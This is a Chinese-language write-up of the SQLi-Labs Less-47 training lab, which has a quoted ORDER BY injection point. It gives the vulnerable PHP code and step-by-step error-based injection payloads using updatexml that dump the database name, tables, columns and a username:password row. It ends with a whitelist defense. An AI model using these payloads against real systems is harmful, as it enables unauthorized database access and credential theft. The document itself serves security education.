# SQLi-Labs Less-47 ORDER BY 注入（单引号） 通关笔记

> L47 = L46 加了单引号。
>
> 闭合从"无"变成 `'`。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-47 (ORDER BY - Error Based - String) |
| 地址 | `http://localhost/sqli-labs/Less-47/?sort=1` |
| 参数 | GET `sort` |
| 类型 | **字符型 + ORDER BY** |
| 闭合 | `'` |

---

## 二、后台代码

```php
$id = $_GET['sort'];
$sql = "SELECT * FROM users ORDER BY '$id'";
print_r(mysqli_error($con1));
```

**注意 `ORDER BY '$id'` —— 用单引号包起来了。**

**闭合符 = `'`**

---

## 三、我的解题步骤

### 步骤 1：确认闭合

```
?sort=1
```

**正常。**

```
?sort=1'
```

**报错。**

```
?sort=1' and 1=1 -- 
```

**恢复正常。**

**闭合是 `'`。**

### 步骤 2：报错注入爆库

```
?sort=1' and updatexml(1,concat(0x7e,database()),1) -- 
```

**实测返回：**

```
XPATH syntax error: '~security'
```

### 步骤 3：爆表

```
?sort=1' and updatexml(1,concat(0x7e,
(select group_concat(table_name) from information_schema.tables
where table_schema=database()),0x7e),1) -- 
```

### 步骤 4：爆字段

```
?sort=1' and updatexml(1,concat(0x7e,
(select group_concat(column_name) from information_schema.columns
where table_name='users' and table_schema=database()),0x7e),1) -- 
```

### 步骤 5：爆数据

```
?sort=1' and updatexml(1,concat(0x7e,
(select concat(username,0x3a,password) from users limit 0,1),0x7e),1) -- 
```

---

## 四、原理分析

### 4.1 字符串型的 ORDER BY 怎么注入

```sql
SELECT * FROM users ORDER BY '1''
```

**多一个引号 → 语法错误。**

**加 `-- ` 注释掉，再写 `and updatexml(...)`：**

```sql
SELECT * FROM users ORDER BY '1' and updatexml(...) -- '
```

**`ORDER BY '1' and xxx` —— 这里 `'1'` 是个字符串常量。**

**`'1' and updatexml(...)` 求值时触发报错。**

> 注意：这在严格意义上"排序依据"变成了布尔值，但报错在求值阶段就发生了。

### 4.2 和 L46 的差别

| | L46 | **L47** |
| --- | --- | --- |
| 写法 | `ORDER BY $id` | `ORDER BY '$id'` |
| 闭合 | 无 | `'` |
| 手法 | 报错注入 | 报错注入 |

---

## 五、踩坑

### 坑 1：不加引号

**L47 需要 `'` 闭合。**

### 坑 2：忘了 `-- ` 的空格

**`-- ` 后面必须有空格。**

### 坑 3：想用 union

**ORDER BY 后面不能接 union。**

---

## 六、防御

```php
$allow = ['1', '2', '3'];
if (!in_array($sort, $allow, true)) {
    $sort = '1';
}
$sql = "SELECT * FROM users ORDER BY $sort";
```

**ORDER BY 必须白名单，不能靠转义。**

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `'` |
| union | 不可用 |
| 手法 | 报错注入 |
| payload | `?sort=1' and updatexml(...) -- ` |

**一句话**：

> **ORDER BY 注入只有两种选择：报错注入，或者盲注。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
